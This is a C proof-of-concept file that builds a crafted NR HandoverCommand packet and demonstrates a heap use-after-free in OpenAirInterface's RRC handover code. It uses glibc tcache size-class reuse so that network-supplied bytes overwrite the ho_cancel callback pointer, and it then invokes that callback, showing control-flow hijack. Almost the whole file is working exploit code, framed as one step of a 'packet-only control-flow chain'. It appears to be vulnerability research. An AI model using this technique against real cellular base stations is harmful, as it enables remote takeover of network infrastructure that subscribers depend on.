/*
 * Validate the RRC-thread half of the packet-only control-flow chain.
 *
 * A previously obtained arbitrary free releases an 80-byte
 * nr_ho_source_cu_t while the UE context still references it.  Decoding an
 * NR HandoverCommand whose handoverCommandMessage is 80 bytes asks glibc for
 * 81 bytes (OCTET_STRING's trailing NUL), which is the same 0x60 size class.
 * The decoder therefore reuses the stale handover source object and copies
 * network-controlled bytes over its callback fields.
 *
 * Build against OAI's generated NR RRC ASN.1 library; this file intentionally
 * uses the real UPER encoder/decoder and generated type descriptors.
 */

#include <assert.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "NR_HandoverCommand.h"
#include "NR_HandoverCommand-IEs.h"
#include "NR_RRCReconfiguration.h"
#include "asn_application.h"
#include "per_decoder.h"
#include "per_encoder.h"

/*
 * The analyzed nr-softmodem DWARF and rrc_gNB_mobility.h place ho_cancel at
 * offset 32 and give nr_ho_source_cu_t a total size of 80 bytes.
 */
typedef void (*ho_cancel_t)(void *rrc, void *ue);
typedef struct source_layout {
  uint8_t prefix[32];
  ho_cancel_t ho_cancel;
  uint8_t suffix[40];
} source_layout_t;

_Static_assert(offsetof(source_layout_t, ho_cancel) == 32,
               "unexpected callback offset");
_Static_assert(sizeof(source_layout_t) == 80,
               "unexpected source-object size");

static unsigned callback_calls;

static void controlled_callback(void *rrc, void *ue)
{
  printf("controlled callback reached: rrc=%p ue=%p\n", rrc, ue);
  callback_calls++;
}

__attribute__((noinline))
static ho_cancel_t load_callback(uintptr_t object_address)
{
  ho_cancel_t callback = NULL;
  memcpy(&callback, (const void *)(object_address + 32), sizeof(callback));
  return callback;
}

static size_t make_handover_command(uint8_t *out, size_t out_size,
                                    const uint8_t payload[80])
{
  NR_HandoverCommand_t command = {0};
  struct NR_HandoverCommand__criticalExtensions__c1 c1 = {0};
  NR_HandoverCommand_IEs_t ies = {0};

  command.criticalExtensions.present =
      NR_HandoverCommand__criticalExtensions_PR_c1;
  command.criticalExtensions.choice.c1 = &c1;
  c1.present =
      NR_HandoverCommand__criticalExtensions__c1_PR_handoverCommand;
  c1.choice.handoverCommand = &ies;
  ies.handoverCommandMessage.buf = (uint8_t *)payload;
  ies.handoverCommandMessage.size = 80;

  asn_enc_rval_t encoded =
      uper_encode_to_buffer(&asn_DEF_NR_HandoverCommand, NULL, &command,
                            out, out_size);
  assert(encoded.encoded > 0);
  return (size_t)((encoded.encoded + 7) / 8);
}

int main(void)
{
  uint8_t payload[80] = {0};
  uint8_t packet[256] = {0};
  ho_cancel_t chosen = controlled_callback;
  memcpy(payload + 32, &chosen, sizeof(chosen));

  /*
   * Construct the network bitstream before placing the victim in tcache, so
   * encoder allocations cannot consume the victim-sized entry.
   */
  size_t packet_size = make_handover_command(packet, sizeof(packet), payload);
  printf("encoded NR HandoverCommand: %zu bytes\n", packet_size);

  source_layout_t *victim = calloc(1, sizeof(*victim));
  assert(victim);
  uintptr_t victim_address = (uintptr_t)victim;
  victim->ho_cancel = NULL;
  printf("live source object: %p (malloc request %zu)\n",
         (void *)victim, sizeof(*victim));

  /*
   * Models free(msg->handoverCommand.buf) after the queued-message overlap
   * has replaced that pointer with the known address of this live object.
   */
  free(victim);

  NR_HandoverCommand_t *decoded = NULL;
  asn_dec_rval_t dr =
      uper_decode_complete(NULL, &asn_DEF_NR_HandoverCommand,
                           (void **)&decoded, packet, packet_size);
  assert(dr.code == RC_OK);
  assert(decoded);
  assert(decoded->criticalExtensions.choice.c1);
  assert(decoded->criticalExtensions.choice.c1->choice.handoverCommand);

  OCTET_STRING_t *message =
      &decoded->criticalExtensions.choice.c1->choice.handoverCommand
           ->handoverCommandMessage;
  printf("decoded 80-byte OCTET STRING: %p\n", (void *)message->buf);
  printf("reclaimed stale source object: %s\n",
         (uintptr_t)message->buf == victim_address ? "yes" : "no");
  assert((uintptr_t)message->buf == victim_address);

  /*
   * Match doRRCReconfiguration_from_HandoverCommand(): try the inner decode,
   * clean it up if partially allocated, then free the outer command.  The
   * latter frees message->buf and writes tcache metadata only at offsets 0-15.
   */
  NR_RRCReconfiguration_t *inner = NULL;
  asn_dec_rval_t inner_dr =
      uper_decode_complete(NULL, &asn_DEF_NR_RRCReconfiguration,
                           (void **)&inner, message->buf, message->size);
  printf("inner RRCReconfiguration decode result: %d\n", inner_dr.code);
  if (inner)
    ASN_STRUCT_FREE(asn_DEF_NR_RRCReconfiguration, inner);
  ASN_STRUCT_FREE(asn_DEF_NR_HandoverCommand, decoded);

  ho_cancel_t overwritten = load_callback(victim_address);
  printf("callback after decoder free: %p (chosen %p)\n",
         (void *)overwritten, (void *)chosen);
  assert(overwritten == chosen);

  overwritten((void *)(uintptr_t)0x11111111,
              (void *)(uintptr_t)0x22222222);
  assert(callback_calls == 1);
  puts("RESULT: network bytes control a surviving RRC handover callback");
  return 0;
}
